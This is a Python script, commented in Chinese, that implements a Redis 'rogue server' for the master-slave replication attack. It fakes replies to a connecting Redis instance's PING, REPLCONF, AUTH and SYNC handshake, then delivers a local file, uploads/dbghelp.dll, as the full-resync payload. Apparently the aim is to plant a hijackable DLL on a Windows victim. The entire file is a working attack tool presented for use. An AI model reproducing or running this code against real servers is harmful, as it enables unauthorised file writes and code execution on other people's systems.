import socket
import re
import sys

CLRF = "\r\n"

def din(sock, cnt, silent=False):
    """从socket接收数据"""
    msg = sock.recv(cnt)
    if b'ERR' in msg:
        header_color_code = "\033[1;31;40m"  # 红色
    else:
        header_color_code = "\033[1;34;40m"  # 蓝色
        
    if not silent:
        if len(msg) < 300:
            print("{}[->]\033[0m {}".format(header_color_code, msg))
        else:
            print("{}[->]\033[0m {}......{}".format(header_color_code, msg[:80], msg[-80:]))
    
    if sys.version_info < (3, 0):
        res = re.sub(r'[^\x00-\x7f]', r'', msg)
    else:
        res = re.sub(b'[^\x00-\x7f]', b'', msg)
    return res.decode()

def dout(sock, msg, silent=False):
    """向socket发送数据"""
    if type(msg) != bytes:
        msg = msg.encode()
    sock.send(msg)
    if not silent:
        if sys.version_info < (3, 0):
            msg = repr(msg)
        if len(msg) < 300:
            print("\033[1;32;40m[<-]\033[0m {}".format(msg))
        else:
            print("\033[1;32;40m[<-]\033[0m {}......{}".format(msg[:80], msg[-80:]))
            
class RogueServer:
    def __init__(self, lport, payload, silent=False):
        self._port = lport
        self._payload = payload
        self._silent = silent
        self._sock = socket.socket(socket.AF_INET, socket.SOCK_STREAM)
        self._sock.setsockopt(socket.SOL_SOCKET, socket.SO_REUSEADDR, 1)
        self._sock.bind(('0.0.0.0', self._port))
        # self._sock.settimeout(120)
        self._sock.listen(10)

    def handle(self, data):
        """处理Redis主从复制请求"""
        resp = ""
        phase = 0
        
        if data.find("PING") > -1:
            resp = "+PONG" + CLRF
            phase = 1
        elif data.find("REPLCONF") > -1:
            resp = "+OK" + CLRF
            phase = 2
        elif data.find("AUTH") > -1:
            resp = "+OK" + CLRF
            phase = 3
        elif data.find("PSYNC") > -1 or data.find("SYNC") > -1:
            resp = "+FULLRESYNC " + "Z" * 40 + " 0" + CLRF
            resp += "$" + str(len(self._payload)) + CLRF
            resp = resp.encode()
            resp += self._payload + CLRF.encode()
            phase = 4
            
        return resp, phase

    def close(self):
        self._sock.close()

    def start(self):
        """启动恶意服务器"""
        print("[*] Starting rogue server on port {}".format(self._port))
        try:
            cli, addr = self._sock.accept()
            print("\033[92m[+]\033[0m Accepted connection from {}:{}".format(addr[0], addr[1]))
            
            while True:
                data = din(cli, 1024, self._silent)
                if len(data) == 0:
                    break
                    
                resp, phase = self.handle(data)
                dout(cli, resp, self._silent)
                
                if phase == 4:
                    print("[*] Payload delivered successfully")
                    break
                    
        except socket.timeout:
            print("[-] Server timeout, no connections received")
        except Exception as e:
            print("\033[1;31;m[-]\033[0m Server error: {}".format(e))
        finally:
            self.close()

lport = 21000
payload = open("uploads/dbghelp.dll", "rb").read()

rogue_server = RogueServer(lport, payload)
rogue_server.start()